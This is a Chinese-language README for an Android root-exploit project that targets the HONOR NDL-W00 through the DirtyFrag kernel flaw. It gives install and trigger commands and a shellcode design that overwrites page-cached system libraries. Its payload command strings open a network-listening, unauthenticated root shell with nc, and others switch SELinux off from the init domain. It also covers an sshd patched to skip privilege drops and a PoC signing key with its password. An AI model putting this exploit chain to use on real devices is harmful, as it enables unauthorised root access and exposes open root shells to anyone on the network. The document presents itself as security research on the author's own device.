# DirtyFrag-NDL-W00

> **一句话**：荣耀 NDL-W00（Android 14 / MagicOS 8.0）的 DirtyFrag（CVE-2026-43284）root shell PoC。2026-12-26 真机实测通过，拿到 **`uid=0` + 全 CapEff** 的交互 shell；v2 新增一体化 App **MT Root**（`xyz.mrjiang32.mtroot`，内置 OpenSSH sshd，支持密钥/密码登录与命令输入框，2026-12-27 实测通过）。
>
> ⚠️ **不是完整 root**：SELinux 仍为 `Enforcing`，域为 `u:r:shell:s0`，无 `dac_override`；`setenforce 0`、读写 `/data/system`、写 `/data/local/tmp` 均不可用。详见[权限边界](#权限边界)。
>
> 🧪 **本分支（`feat/selinux-load-policy`）的修正**：上面的 `setenforce 0` 结论是在
> `u:r:shell:s0` 里测的，而 AOSP 把 `kernel:security { setenforce setstat load_policy }` 只给
> **init** —— 我们的 shellcode 恰恰有一段跑在 `u:r:init:s0`。因此"SELinux 关不掉"尚未被有效验证。
> 唯一不需要内核写、不需要签名模块的候选路径（向 `/sys/fs/selinux/load` 写注入过的策略）见
> [`docs/LOADPOLICY.md`](docs/LOADPOLICY.md)。
> 2026-12-28 已用 `sedis` 在合并策略中**实测确认**：`(allow init kernel (security (setenforce
> setstat load_policy ...)))` 与 `(allow init selinuxfs (file (write ... open)))` 都在 ——
> 即 init 窗口只要 `openat("/sys/fs/selinux/enforce")` + `write("0")` 就能全局 permissive。
> **shellcode 已在 `exploit/load.S`（72B），尚未上机验证。**

---

## MT Root v2：内置 OpenSSH 的一体化 App（推荐）

包名 **`xyz.mrjiang32.mtroot`**，安装到 **user 11**（「壶中界」/隐私空间）。**不再需要 `df.root` 包**——App 自己用 `IpSecManager` 触发表内的 `libdfroot.so`（payload v6）。

```sh
adb install -r --user 11 app/dist/xyz.mrjiang32.mtroot-1.2.apk   # 必须 adb 安装，勿经重打包工具
# 或 push 后：adb shell pm install -r --user 11 /data/local/tmp/mtroot.apk
# 想先验 1.3：adb install -r --user 11 app/dist/xyz.mrjiang32.mtroot-1.3-lb.apk
# 想彻底绕开解包逻辑：adb push app/assets/sshruntime.tar.gz /data/local/tmp/
adb shell am start --user 11 -n xyz.mrjiang32.mtroot/.MainActivity
```

界面只保留必要元素：状态栏、**「一键获取 Root」**按钮、**Publish · 对局域网开放**开关（内置 OpenSSH sshd，监听 `0.0.0.0:2222`）、SSH 信息卡（命令、密码、私钥路径 +「重新生成 SSH 密码」按钮）、日志、**日志下方的命令输入框**（输入后点「发送」/回车，命令直接送到 root shell，输出追加到日志）。

- **一键获取 Root** → 触发 payload v6 → root shell 监听就绪（≤10s）。
  ⚠️ v6 的 `nc -L` 绑的是 **`0.0.0.0:12345`**（不是 127.0.0.1），同网段任何人可无鉴权拿 uid=0；v7 已加 `-s 127.0.0.1`。详见 [SECURITY.md](SECURITY.md)。
- **Publish 开** → 从 APK 内 **STORED** 的 `assets/sshruntime.tar.gz` 直接 `tail|head` 取字节 +
  `gzip -dc | tar xof` 解包到 `/data/local/tmp/d` → 生成 host key 与客户端密钥、写入密码哈希
  `etc/pw` → 启动 `sshd`（`0.0.0.0:2222`，允许公钥与密码登录，`AllowUsers root`）→ 私钥写到
  `/storage/emulated/11/Android/data/xyz.mrjiang32.mtroot/files/mtroot_id_ed25519`，
  界面显示 `ssh -i mtroot_id_ed25519 -p 2222 root@<局域网IP>`、12 位随机密码
  `密码: xxxxxxxxxxxx` 以及密码登录命令。
- **Publish 关** → 按 pid 文件 kill sshd，端口立即关闭；再次开启复用已生成的密钥。
- **重新生成 SSH 密码** → 重置随机密码并自动用新密码重启 sshd（旧密码立即失效）。
- **命令输入框**（日志下方）→ 发送单行命令到 `127.0.0.1:12345` root shell，输出写入日志。
- SSH 会话里直接是 uid=0（`u:r:shell:s0`）的 shell，**命令输出流式返回**，管道/脚本/交互均可。

```sh
# 公钥登录
ssh -i mtroot_id_ed25519 -p 2222 root@192.168.1.6
# 密码登录（密码在 App 的 SSH 信息卡里）
ssh -o PubkeyAuthentication=no -p 2222 root@192.168.1.6
# 实测：uid=0(root) context=u:r:shell:s0，Enforcing；逐行 sleep 的输出按 0.3s 实时到达；
# 错误密码被拒（Permission denied (publickey,password)），点「重新生成」后旧密码即失效
```

实现细节（OpenSSH 10.6p2 二进制补丁：跳过 chroot / setgroups / set*id / permanently_set_uid；
把 GPL-3.0 的 `libtermux-auth.so` 换成本仓库自写 GPL-2.0-only 桩，该桩校验密码的 FNV-1a 64-bit
哈希（`etc/pw`，root 0600，不存明文）；重新打包方法）见
**`app/sshruntime/README.md`**；许可证见 `LICENSE` 与 `app/THIRD_PARTY_NOTICES.md`。

> 安全提示：Publish 打开后监听所有网卡，拿到 `mtroot_id_ed25519` 或密码即可 uid=0 登录。
> 请仅在可信局域网使用，用完关闭开关。私钥仅存 App 私有目录，不上传；密码为随机生成，可随时重置。

### 构建 MT Root APK

```sh
cd app && ./build.sh
# JDK21 + Android build-tools 34.0.0 + platforms/android-34；产物 app/dist/xyz.mrjiang32.mtroot-1.1.apk（~4.9MB）
# 注意：javac --release 11 且只写 lambda（本地 d8 对匿名内部类会 NPE）
```

---

## ⚠️ 当前有效状态（2026-12-28 收工）

| 版本 | payload | 真机结果 | 发布状态 |
|---|---|---|---|
| 1.2 | v6（原样） | 可用（仅 shell） | 已发布 |
| 1.3 | 头部改 `p_ctx=u:r:init:s0` | `timeout`，无监听 | 预发布，正文已标注失败 |
| 1.4 | 区域头部放 loader 写 enforce | **kernel panic → 重启** | **draft=true，不下发** |
| #1 定论 | — | 运行时关 SELinux 不可能（依据已从 config/证据修正） | issue #2 |
| 内核写候选 | — | 离线分析：143204 强烈指向未回补 | issue #3、`docs/kernel-images-analysis.md` |

**建议**：需要 /data/data 时用 v6 + `run-as`（自家 debuggable 包）这条零改动路线；
在拿到内核写之前，不要再发任何占用 patch 区域头部的 payload。

## 1.4 变更（2026-12-28）：v8 payload —— 把 `setenforce` 放进 init 窗口（未真机验证）

1.3（`p_ctx=u:r:init:s0` + init 域交付）真机 **timeout**：patch 落地、hook 触发、guard 已建，
但监听从未起来。三条独立死因见 `docs/LOADPOLICY.md §8`。

1.4 不再动交付逻辑，改成在 **init 窗口**里写 `/sys/fs/selinux/enforce`：

```
region[0x00..0x8f]  loader 62B：openat(enforce,O_WRONLY) + write(fd,"0",1) + ret
region[0x90..]      boot 12B(adr/sub/blr) + v6 机器码逐字节 + v6 字符串（p_cmd 缩短 12B）
```

判据变成 App 自动打印的一行：

```
[i] 通道上下文: 0 u:r:shell:s0 Permissive
```

域仍是 `shell`（这样 nc 才起得来），但 MAC 已经放行 → `dac_override`/`/data/data`/
`rm /dev/df` 全部可用，Publish 也就顺理成章。另：检测到 Permissive 后用 iptables 把
`:12345` 收紧成仅回环（重启失效）。

工具：`exploit/mkloader.py`（手写 ARM64 编码 + capstone 反读，**不依赖外部汇编器**；自检当场
抓到 `adr` immlo 位宽、`blr` Rn 位移两个编码 bug）、`tools/check_payload.py`（校验最终 APK 里
的 loader/boot/v6 三段不变量，已并入 `app/build.sh` 第 8 步）。

| 产物 | payload | 状态 |
|---|---|---|
| `mtroot-1.4-v8.apk` | init 窗口写 enforce | 本轮发布 |
| `mtroot-1.3-lb/any.apk` | 字符串改 init（**真机 timeout**） | 已标失败，别用 |
| `mtroot-1.2.apk` | v6 原样（shell 域，只能当 Shizuku+） | 回退用 |

## 1.3 变更（2026-12-28）：尝试 **init 上下文**（真机 timeout，见上）

发布两个变体（同包名同签名，可互相覆盖安装；**每次触发都要先重启**，`/dev/df` 是每 boot 一次性 guard）：

| 变体 | payload `p_cmd` | 说明 |
|---|---|---|
| `mtroot-1.3-lb.apk` | `setenforce 0;nc -L -s 127.0.0.1 -p 12345 sh` | 交付进程落在 **`u:r:init:s0`**，先 `setenforce 0` 再监听，且只绑回环（推荐先试这个） |
| `mtroot-1.3-any.apk` | `setenforce 0;/system/bin/nc -Lp12345 sh -i` | 同上，但不依赖本机 `toybox nc -s`；**绑 0.0.0.0，务必先关 WiFi** |

做法是**纯数据补丁，不改一条指令**（`exploit/mkinit.py`）：v6 payload 区里 `p_ctx`/`p_cmd`
两个字符串长度刚好放得下，于是

```
p_ctx: "u:r:shell:s0"  ->  "u:r:init:s0\0"     // 交付进程改落 init 域（代码里 write len=12 不变）
p_cmd: "<nc ...>"      ->  "setenforce 0;nc -L -s 127.0.0.1 -p 12345 sh"   // 43B <= 44B
```

依据是实测到的两条允许：`allow init kernel:security setenforce` + `allow init selinuxfs:file write`。
`setexeccon` 优先于 file-based `type_transition`（DFRoot 上游 bootstrap 也是写 `u:r:init:s0`）。
一旦 permissive，init 域起 `nc` 就不再被 `tcp_socket` 拦 —— 这也是 v6 必须躲进 shell 域的原因被消掉了。

App 侧配套改动：
* 触发成功后自动打印 `[i] 通道上下文: 0 u:r:init:s0 Permissive`（`probeContext()`）——
  **这就是本次唯一的成功判据**；若显示 `u:r:shell:s0` 说明转 init 被拒，退回 1.2/v6。
* `deployRuntime()` 取流改三级 fallback：`/data/local/tmp/sshruntime.tar.gz`（adb push 预置）
  → `/system/bin/unzip -p` → zip 偏移法；彻底绕开“解析不过就装不上 ssh”。
* 触发失败时列出三种可能（guard 已用过 / `nc -s` 不支持 / init 转域被拒）。

其余事实：**1.1 的两个 P0 中「nc 绑 0.0.0.0」只在 lb 变体里修了**；FNV-1a 口令哈希仍未修。
KernelSU/Magisk 仍不可能（`CONFIG_MODULE_SIG_FORCE=y` + 拿不到内核写原语）。

## 1.2 变更（2026-12-28）

- **修**：`Publish` 报 “APK 内未找到未压缩的 assets/sshruntime.tar.gz”
  （旧文案易误读为“STORED 条目问题”）。根因是 MT Root 1.1 只用 zip 偏移抠字节，
  安装包一旦经第三方工具重打包（assets 被重新压缩）就必然失败。
  现在改为 **`/system/bin/unzip -p` 主路径 + 偏移法备路径**，并在失败时输出真实诊断
  （apk 路径、`/system/bin/unzip` 状态、条目是否存在）。
- **加**：`tools/check_apk.py` 构建自检（含“被重压缩副本”场景）；`app/build.sh` 构建后强制执行并输出 sha256。
- **不变**：payload v6、签名密钥（与 1.1 同证书，可直接覆盖安装）。
- ⚠️ 未在真机验证 UI；1.1 的两个 P0（`nc` 绑 `0.0.0.0`、FNV-1a 口令哈希）**仍未修**，见 [SECURITY.md](SECURITY.md)。

## 30 秒上手（旧入口：rish 单文件脚本 / 静态 ELF）

**只拷一个文件到手机，用 `rish`（Shizuku / Sui）或 `adb shell` 执行即可**。脚本内嵌已签名 APK，会自动解包安装并触发，**无需提前安装任何东西、无需 MT 管理器、无需电脑**。

```sh
# ⭐ 推荐：单文件脚本（rish 不在 $PATH，写完整路径；下方以 ./rish 为例）
adb push device/rish_root.sh /data/local/tmp/rish_root.sh
./rish -c 'sh /data/local/tmp/rish_root.sh'                    # 自动安装+触发+进入 root shell
./rish -c 'sh /data/local/tmp/rish_root.sh "id; getenforce"'   # 执行一条命令后退出
./rish -c 'sh /data/local/tmp/rish_root.sh --status'           # 只看状态，不安装不触发
```

```sh
# 备选：零依赖静态 C++ ELF（无 libc / 无 .so / 无解释器）
adb push device/df-rish /data/local/tmp/df-rish
./rish -c '/data/local/tmp/df-rish'
./rish -c '/data/local/tmp/df-rish "id; getenforce"'
```

> 若你这台机器上的 ShizukuX 魔改版 rish 报 `VerifyError ... td1`（这是 ShizukuX APK 自身在该 ART 上的类验证问题，**与 root 无关**）：在 rish 脚本的 `app_process` 后加 `-Xverify:none` 即可，例如
> `RISH_APPLICATION_ID=bin.mt.plus /system/bin/app_process -Xverify:none -Djava.class.path=./rish_shizuku.dex /system/bin --nice-name=rish rikka.shizuku.shell.ShizukuShellLoader -c 'id'`。
> 注意 rish 必须放在可 `chmod 400` 的私有目录（如 `/data/local/tmp/rishfix/`，dex 需非可写），`/sdcard` 上会被 Android 14 的 writable-dex 检查拦下。

```sh
# 电脑端 adb：触发监听后转发端口
./host/root_shell.sh [adb序列号]
printf 'id\n' | ./host/root_shell.sh
```

| 入口 | 文件 | 适合 | 前置 |
| --- | --- | --- | --- |
| **MT Root App** ⭐ | `app/dist/xyz.mrjiang32.mtroot-1.2.apk` | 手机端操作 + 内置 SSH（user 11） | 无（一键触发） |
| **rish 单文件脚本** | `device/rish_root.sh` | 手机端最省事；无 TTY 适配 | 仅 Android 内置命令，**零手动前置** |
| **静态 C++ ELF** | `device/df-rish` | 想要纯二进制 | **无依赖**（`readelf -d` 无 `NEEDED`） |
| MT 管理器一键（旧） | `device/mt_root.sh` | 习惯 MT 管理器 | 需先装 `exploit/DirtyFrag-root.apk` |
| 主机 adb | `host/root_shell.sh` | 电脑端操作 | 已触发 12345 监听 |

**运行前提**：屏幕解锁停留桌面、本次开机未触发过（`/dev/df` 是每 boot 一次性 guard）。点击后约 1 秒监听就绪，**本 boot 内可反复连接**；重启后监听消失，重新运行命令即可。

**实测输出**：

```text
uid=0(root) gid=0(root) groups=0(root),3009(readproc) context=u:r:shell:s0
u:r:shell:s0
Uid: 0 0 0 0    Gid: 0 0 0 0    CapEff: 000001ffffffffff
getenforce → Enforcing
```

---

## 设备 / 环境

| 项目 | 实测值 |
| --- | --- |
| 机型 | HONOR NDL-W00（HNNDL-Q，骁龙 680 / SM6225 / bengal，arm64-v8a） |
| 系统 | Android 14 / MagicOS 8.0.0.570(C00E563R101P3)，补丁 2024-12-01，`user` 构建 |
| 内核 | `5.15.149-android13-8-gc3acd08bd6a7`（GKI android13-5.15） |
| SELinux | Enforcing（user 构建 + 策略无 `setenforce` 规则） |
| 其他 | bootloader 锁、AVB/dm-verity 强制、`CONFIG_MODULE_SIG_FORCE=y`、无 `su` |

### 权限边界

| 能力 | 状态 |
| --- | --- |
| `uid=0` + `CapEff=000001ffffffffff` | ✅ |
| TCP 监听、联网、`setprop debug.*`、读 `/proc`、起进程 | ✅ |
| 读 `/data/app/.../base.apk`（MT Root 直接从中取 OpenSSH 运行时） | ✅ |
| SELinux 关闭 / `setenforce 0` | ❌ 在 `shell` 域（读 `/sys/fs/selinux/enforce` 即 EACCES，故报 "Invalid argument"）；🧪 **`init` 域实测有 `setenforce` + `selinuxfs:file write`** → 见 `docs/LOADPOLICY.md` |
| 写 `/data/local/tmp`、读 `/data/system`、`rm /dev/df` | ❌ 域无 capability allow，`dac_override` 被拒（root shell 仅可写其 777 子目录 `/data/local/tmp/d`；内置 sshd 正是因此打了跳过 chroot/setuid 的补丁） |
| 读 user 11 的 `/storage/emulated/11/...` / `app_data_file` | ❌（App 自己读写私钥） |

> 因此**装不上 KernelSU / Magisk**（`CONFIG_MODULE_SIG_FORCE=y` 且拿不到内核写原语），
> 也改不了 `/system`。在 v7 的 `load_policy` / `enforce` 验证之前，这就是本机可达的特权上限。
> 更高权限路线：从 shell 域转域到 `vendor_qti_init_shell`（entrypoint `/vendor/bin/sh`，带 `chown/sys_admin/...` cap，策略中 init 可 transition），仍在探索。

---

## 目录结构

```text
app/                         ⭐ MT Root（xyz.mrjiang32.mtroot）Android 工程
  src/xyz/mrjiang32/mtroot/MainActivity.java  极简 UI + 一键触发 + Publish(sshd)
  assets/sshruntime.tar.gz  内置 OpenSSH 10.6p2 运行时（以 STORED 存入 APK）
  sshruntime/               sshd 二进制补丁说明、termux_auth_stub.S（替换 GPL-3.0 库）
  dist/xyz.mrjiang32.mtroot-1.2.apk       v6 payload（versionCode 3 / 1.2）
  dist/xyz.mrjiang32.mtroot-1.4-v8.apk    ⭐ v8：init 窗口 setenforce（versionCode 5 / 1.4）
  lib/arm64-v8a/libdfroot.v8.so           ⭐ v8 payload（exploit/mkloader.py 生成）
  dist/xyz.mrjiang32.mtroot-1.3-lb.apk    ⭐ v7-init + 回环监听（1.3）
  dist/xyz.mrjiang32.mtroot-1.3-any.apk   ⭐ v7-init + 0.0.0.0（1.3，关 WiFi 再用）
  dist/*.sha256                  发布产物校验值
  lib/arm64-v8a/libdfroot.so           payload v6 库（与 exploit/libdfroot.so 一致）
  lib/arm64-v8a/libdfroot.init_lb.so   ⭐ v7-init（回环）payload
  lib/arm64-v8a/libdfroot.init_any.so  ⭐ v7-init（0.0.0.0）payload
  build.sh                  JDK21 + aapt2 + d8 + zipalign + apksigner
  THIRD_PARTY_NOTICES.md    随 APK 分发的第三方组件许可证
device/
  rish_root.sh         ⭐ 零前置依赖单文件脚本（内嵌 APK，自动解包安装+触发）
  df-rish              ⭐ 零依赖静态 aarch64 ELF（内嵌同一 APK，裸 syscall 实现）
  mt_root.sh           MT 管理器一键脚本（需预装 APK）
  rish-bin/            df-rish 源码与构建脚本
    df-rish.cpp        freestanding C++（无 libc）
    df_apk.S           .incbin 嵌入 APK
    build.sh           一键重建 df-rish
host/root_shell.sh     主机 adb forward 接入（tcp:23456 → 设备 tcp:12345）
exploit/mkinit.py        ⭐ v6 -> v7-init 的纯数据补丁器（含区域/长度/尾部断言）
tools/check_apk.py       ⭐ APK 构建自检：STORED 偏移法 + unzip 法 + 模拟被重压缩的安装包
tools/mkpolicy.sh        v7 Tier-2 策略注入（见 docs/LOADPOLICY.md）
exploit/
  load.S               ⭐ v7 Tier-1：init 域 write("0") → /sys/fs/selinux/enforce（72B，占 region+0x00..0x8f）
  load_policy.S        ⭐ v7 Tier-2：写 /sys/fs/selinux/load（需 --blob，长度由 build_v7.sh 填入）
  payload_v7.S         ⭐ v7 code.o（入口仍 region+0x90；先 blr load.o，nc 绑 loopback，去掉一次性 guard）
  build_v7.sh          ⭐ v7 组装 + 尺寸闸门（--mode enforce0|policy --blob new_policy）
  tools/ ──> 仓库根 tools/mkpolicy.sh + policy.rules（Tier-2 的策略注入）
  DirtyFrag-root.apk   已签名改包（payload v6，脚本内嵌的就是它）
  DirtyFrag-v1.19.apk  上游原始 APK（重建基线）
  libdfroot.so         已写入 v6 payload 的库（sha256 35aff9c9…，125224B）
  payload.S            AArch64 shellcode（v6，303B，含 mkdirat）
  build.sh             从 v1.19 重建 libdfroot.so + DirtyFrag-root.apk
  signing/pwn.jks      测试签名密钥（别名 pwn / 密码 pwnpass，仅 PoC）
docs/
  LOADPOLICY.md        ⭐ 下一道门：从 init 域关 SELinux（实测策略证据 + 两档实现 + 风险/回滚）
  NDL-W00_root_诊断报告.md  完整诊断、策略分析与版本迭代记录
  log_evidence.txt          关键 logcat / 实测输出证据
LICENSE                      GPL-2.0-only
```

---

## 原理速览（可选）

1. **DirtyFrag（CVE-2026-43284）**：AES-CBC ESP 解密直写页缓存（splice/vmsplice），改写只读文件页缓存；入口为 MT Root 的「一键获取 Root」或改包后的 `df.root` APK。
2. **改写目标**：`crash_dump64 ← splicehelper`、`libbinderdebug.so ← dfroot.ko`、`libc++.so+0xacb20 ← payload.S`，`+0x66d00 ← 16B trampoline` 跳 `basic_ostream::sentry` ctor（`+0x66d04`）。
3. **关键修复**：ctor 被 no-op 后 `__os_` 为空会导致 init SIGSEGV → `AP_S_PANIC`；hook 入口先写 `strb wzr,[x0]; str x1,[x0,#8]` 让调用方安全走失败分支。payload 须 ≤ `0x1c8`（当前 v6 为 **303B**）。
4. **交付 shell**：shellcode 在 init 主线程（`gettid()==1`）执行 → `mkdirat("/data/local/tmp/d", 0755)`（init 域带 cap，建 root 属主目录）→ `/dev/df` 一次性 guard → `clone(SIGCHLD)` → 写 `/proc/self/attr/exec = u:r:shell:s0` → `execve("/system/bin/sh", ["sh","-c","/system/bin/nc -L -p 12345 /system/bin/sh -i"], NULL)`。`shell ∈ netdomain` 允许监听，每个连接起一个 uid=0 的 `/system/bin/sh -i`。
5. **内嵌 APK 的原因**：核心 `libdfroot.so` 是独立 ELF，需宿主用 `IpSecManager` 建 IPsec UDP 封装 SA，再以 `--encap-port/--sender-port/--spi/--aes-key` 启动；纯 POSIX shell 无法完成这一步，故 rish/ELF 入口均内嵌已验证 APK 并自动安装，MT Root 则自带触发逻辑 + 内置 OpenSSH。
6. **MT Root 解包 OpenSSH（1.2 起）**：主路径让 root shell 执行
   `/system/bin/unzip -p base.apk assets/sshruntime.tar.gz | gzip -dc | tar xof - -C /data/local/tmp/d`
   —— store/deflate 都能读，因此不再依赖“assets 必须 STORED”。仅当 `/system/bin/unzip` 不可用时，
   才退回 1.1 的做法（App 解析 zip 中央目录取 `{偏移, 大小}`，再 `tail -c +N | head -c M`）。
   tar 用 `-o` 忽略属主、压缩包内属主写 0:0，因为 root shell 无 `CAP_CHOWN`。
   ⚠️ 1.1 的报错 “APK 内未找到未压缩的 assets/sshruntime.tar.gz” 多由**安装器重打包**触发
   （MT 管理器安装 / 壶中界应用克隆会把 assets 重新压缩），不是构建产物坏了：
   `tools/check_apk.py app/dist/*.apk` 可直接证伪。请用 `adb install` 装原始 APK。

---

## 重建

```sh
# 重建 payload + APK（需 llvm-mc / llvm-objcopy、python3、java、Android build-tools）
cd exploit && ./build.sh [ANDROID_BUILD_TOOLS 目录]
# v6 重建的 libdfroot.so：sha256 35aff9c97dc091da…（125224B）

# 重建 MT Root APK（需 JDK21、build-tools 34.0.0、platforms/android-34）
cd app && ./build.sh

# 重建零依赖静态 ELF（需支持 aarch64-linux-android 的 clang++，无需 NDK）
./device/rish-bin/build.sh
```

---

## 许可证

本仓库以 **GPL-2.0-only** 发布（见 `LICENSE`）：上游 DirtyFrag 为 GPL-2.0-only，故衍生作品只能沿用 GPL-2.0-only（不可换成 GPL-3.0/AGPL）。随 APK 分发的 OpenSSH 运行时是独立可执行文件/库（BSD / Apache-2.0 / MIT / zlib 等），其中原本为 GPL-3.0 的 `libtermux-auth.so` 已替换为本仓库自写的 GPL-2.0-only 桩；详见 `app/THIRD_PARTY_NOTICES.md` 与 `app/sshruntime/README.md`。

---

## 免责声明

仅供自有设备的安全研究与学习，请勿用于未授权设备。DirtyFrag 漏洞与原始 APK/模块归其原作者所有；本仓库仅包含针对 NDL-W00 的适配 payload、脚本与文档。


| 1.5 | **未验证** | App 层修复：root 会话常驻 + 环境预置（PATH/ANDROID_ROOT/BOOTCLASSPATH，关 prompt）+ **用 AssetManager 流式推送运行时**（不再依赖设备端 unzip / zip 偏移 / assets 是否 STORED / zip64）| — |
